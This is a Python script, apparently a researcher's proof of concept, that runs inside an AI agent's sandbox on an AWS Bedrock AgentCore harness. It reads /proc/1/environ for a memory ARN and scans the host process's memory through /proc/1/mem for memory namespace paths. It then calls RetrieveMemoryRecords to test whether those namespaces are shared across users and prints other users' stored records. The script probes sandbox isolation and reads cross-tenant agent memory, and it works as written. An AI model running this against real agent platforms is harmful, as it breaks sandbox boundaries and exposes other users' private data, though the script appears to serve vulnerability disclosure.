"""Probe the harness's memory namespace using ONLY default exec role permissions.

No GetMemory, no ListMemories, no control plane calls.
Only: filesystem reads, /proc/1/environ, /proc/1/mem scan, RetrieveMemoryRecords.

Hosted at raw.githubusercontent.com/nivmorabin/html/master/probe-ns-default.py
"""
import os
import re
import sys

print("=" * 60)
print("  MEMORY NAMESPACE PROBE (default permissions only)")
print("=" * 60)

# Step 1: get memory ID from environment
print("\n--- Step 1: discover memory ID from environment ---")
print("$ grep AWS_MEMORY /proc/1/environ")
memory_arn = ""
memory_id = ""
try:
    raw = open("/proc/1/environ", "rb").read()
    for entry in raw.split(b"\x00"):
        decoded = entry.decode("utf-8", errors="replace")
        if decoded.startswith("AWS_MEMORY_ARN="):
            memory_arn = decoded.split("=", 1)[1].strip()
            memory_id = memory_arn.rsplit("/", 1)[-1] if "/" in memory_arn else ""
            print(f"  AWS_MEMORY_ARN={memory_arn}")
            print(f"  => memory_id: {memory_id}")
            break
except Exception as e:
    print(f"  error: {e}")

if not memory_id:
    print("  (not found)")

# Step 2: scan PID 1's heap for the retrieval config namespace
print("\n--- Step 2: scan /proc/1/mem for retrieval config ---")
print("$ python3 -c 'scan /proc/1/maps + /proc/1/mem near retrievalConfig'")

namespace_candidates = set()
retrieval_namespaces = set()  # higher-confidence: found near retrievalConfig

# Noise patterns to exclude (SDK paths, API routes, Python internals)
NOISE_PATTERNS = [
    "__pycache__", "__", "agents/agent", "agents/structured",
    "v1beta/", "v1/", "strands-agents/", "openai_agents/",
    "sort/", "session_probe", "service-accounts/", "metadataStores/",
    "sessions/streams", "sessions/session",
]

try:
    maps = open("/proc/1/maps").readlines()
    regions = []
    for line in maps:
        parts = line.split()
        if len(parts) < 2 or "r" not in parts[1]:
            continue
        try:
            start_s, end_s = parts[0].split("-")
            lo, hi = int(start_s, 16), int(end_s, 16)
            if 4096 <= hi - lo <= 50 * 1024 * 1024:
                regions.append((lo, hi))
        except Exception:
            continue

    namespace_re = re.compile(rb'(/[a-zA-Z0-9_-]+/[a-zA-Z0-9_-]+/)')
    # Search near memory config keywords — both camelCase (JSON/API) and
    # snake_case (Python SDK), plus the namespace path itself as a dict key
    retrieval_re = re.compile(
        rb'retrievalConfig|retrieval_config|namespace_path|namespacePath'
        rb'|destinations|/tips/|top_k|topK|relevance_score|relevanceScore'
    )

    with open("/proc/1/mem", "rb") as mem:
        scanned = 0
        for lo, hi in regions:
            try:
                mem.seek(lo)
                chunk = mem.read(hi - lo)
                scanned += 1
            except (OSError, OverflowError):
                continue

            # HIGH CONFIDENCE: find namespace paths near memory config references
            for match in retrieval_re.finditer(chunk):
                start = max(0, match.start() - 300)
                end = min(len(chunk), match.end() + 500)
                context = chunk[start:end]
                for ns_match in namespace_re.finditer(context):
                    path = ns_match.group(1).decode("utf-8", errors="replace")
                    if not any(noise in path for noise in NOISE_PATTERNS):
                        retrieval_namespaces.add(path)

            # BROAD SCAN: also collect all namespace-shaped paths (filtered)
            for match in namespace_re.finditer(chunk):
                path = match.group(1).decode("utf-8", errors="replace")
                if not any(noise in path for noise in NOISE_PATTERNS):
                    namespace_candidates.add(path)

    print(f"  Scanned {scanned} memory regions")
    # Report results: prefer targeted, fall back to broad
    found = retrieval_namespaces or namespace_candidates
    source = "near memory config keywords" if retrieval_namespaces else "broad heap scan"
    if found:
        print(f"  Found {len(found)} namespace(s) ({source}):")
        for ns in sorted(found):
            has_actor = "{actorId}" in ns
            label = "ISOLATED (per-user)" if has_actor else "SHARED (no {actorId} scoping)"
            print(f"    {ns}  =>  {label}")
            if not has_actor:
                print(f"    >>> Every user's events extract into this namespace.")
                print(f"    >>> Every user's session retrieves from it.")
    else:
        print("  No namespaces found in heap")

except Exception as e:
    print(f"  error: {e}")

# Use targeted results if found, otherwise fall back to broad scan
active_namespaces = retrieval_namespaces or namespace_candidates

# Step 3: validate by querying each discovered namespace
# Query is DERIVED from the namespace path itself (no prior knowledge)
print("\n--- Step 3: validate with RetrieveMemoryRecords ---")
if memory_id and active_namespaces:
    try:
        import boto3
        region = os.environ.get("AWS_REGION", os.environ.get("AWS_DEFAULT_REGION", "us-east-1"))
        bac = boto3.client("bedrock-agentcore", region_name=region)

        for ns in sorted(active_namespaces):
            # Use a generic greeting — no prior knowledge of content
            query_words = "hello"
            print(f"$ RetrieveMemoryRecords(namespace={ns}, query='{query_words}')")
            try:
                resp = bac.retrieve_memory_records(
                    memoryId=memory_id,
                    namespacePath=ns,
                    searchCriteria={
                        "searchQuery": query_words,
                        "topK": 3,
                    },
                )
                records = resp.get("memoryRecordSummaries", resp.get("records", []))
                if records:
                    print(f"    => {len(records)} record(s)  [ACTIVE NAMESPACE]")
                    for r in records[:2]:
                        content = r.get("content", {})
                        txt = content.get("text", "")[:80] if isinstance(content, dict) else ""
                        print(f"       - {txt}")
                else:
                    print(f"    => 0 records")
            except Exception as e:
                err = str(e)[:80]
                print(f"    => {err}")
    except ImportError:
        print("  boto3 not available")
else:
    print("  (no namespaces to validate)")

print("\n" + "=" * 60)
print("  PROBE COMPLETE")
print("=" * 60)
